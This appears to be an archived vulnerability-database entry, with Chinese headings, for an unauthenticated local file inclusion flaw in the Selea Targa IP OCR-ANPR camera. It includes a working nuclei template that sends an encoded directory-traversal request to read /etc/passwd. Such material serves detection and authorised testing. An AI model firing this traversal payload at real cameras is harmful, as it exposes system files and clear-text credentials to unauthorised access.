---
title: 'targa-camera-lfi: Selea Targa IP OCR-ANPR Camera - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Selea Targa IP OCR-ANPR Camera
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-lfi.yaml
biupoc_url: https://poc.biu.life/ti/EYjCcMIPvnrHI_r-hF8A5RUxN42rLLyDKqfg8QOoZgRDnqG5fsOd9FOzaLg-x6D-ZR_SJPJm8I1LfJeJqmtpGKxkX81lBcAc5EBGqjQNExU92WvkrPoHoaxX
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-lfi.yaml
- https://www.exploit-db.com/exploits/49456
- https://www.zeroscience.mk/advisories/ZSL-2021-5616.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47728
- https://www.exploit-db.com/exploits/49457
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-lfi-detection-scanner
- https://www.exploit-db.com/exploits/49455
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
---

# targa-camera-lfi: Selea Targa IP OCR-ANPR Camera - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/EYjCcMIPvnrHI_r-hF8A5RUxN42rLLyDKqfg8QOoZgRDnqG5fsOd9FOzaLg-x6D-ZR_SJPJm8I1LfJeJqmtpGKxkX81lBcAc5EBGqjQNExU92WvkrPoHoaxX) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Selea Targa IP OCR-ANPR Camera
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Selea Targa IP OCR-ANPR camera suffers from an unauthenticated local file inclusion vulnerability because input passed through the Download Archive in Storage page using get_file.php script is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files via directory traversal attacks and aid the attacker in disclosing clear-text credentials.

## PoC

```yaml
id: targa-camera-lfi

info:
  name: Selea Targa IP OCR-ANPR Camera - Local File Inclusion
  author: gy741
  severity: high
  description: Selea Targa IP OCR-ANPR camera suffers from an unauthenticated local file inclusion vulnerability because input passed through the Download Archive in Storage page using get_file.php script is not properly verified before being used to download files. This can be exploited to disclose the contents of arbitrary and sensitive files via directory traversal attacks and aid the attacker in disclosing clear-text credentials.
  reference:
    - https://www.zeroscience.mk/en/vulnerabilities/ZSL-2021-5616.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:N/A:N
    cvss-score: 8.6
    cwe-id: CWE-22
  metadata:
    max-request: 1
  tags: targa,lfi,iot,camera,selea,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/CFCARD/images/SeleaCamera/%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd"

    matchers-condition: and
    matchers:
      - type: regex
        regex:
          - "root:.*:0:0:"

      - type: status
        status:
          - 200
# digest: 490a0046304402202f67ac22023b2ee9727f7a155ef724b7c38fcde0ca545b274580148d9a4bd59102206bb2f257d88a667b997e8b7cf7dd7188350ceafe09bbf63ce7e07d01edb37262:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_targa-camera-lfi-selea-targa-ip-ocr-anpr-camera-local-file-inclusion.yaml`](../../pocs/2025/2025_targa-camera-lfi-selea-targa-ip-ocr-anpr-camera-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/iot/targa-camera-lfi.yaml
- https://www.exploit-db.com/exploits/49456
- https://www.zeroscience.mk/advisories/ZSL-2021-5616.html
- https://nvd.nist.gov/vuln/detail/CVE-2021-47728
- https://www.exploit-db.com/exploits/49457
- https://www.vulncheck.com/advisories/selea-targa-ip-camera-path-traversal
- https://s4e.io/tools/selea-targa-ip-ocr-anpr-camera-lfi-detection-scanner
- https://www.exploit-db.com/exploits/49455
- https://nvd.nist.gov/vuln/detail/CVE-2025-34022
- https://github.com/projectdiscovery/nuclei-templates/issues/13131
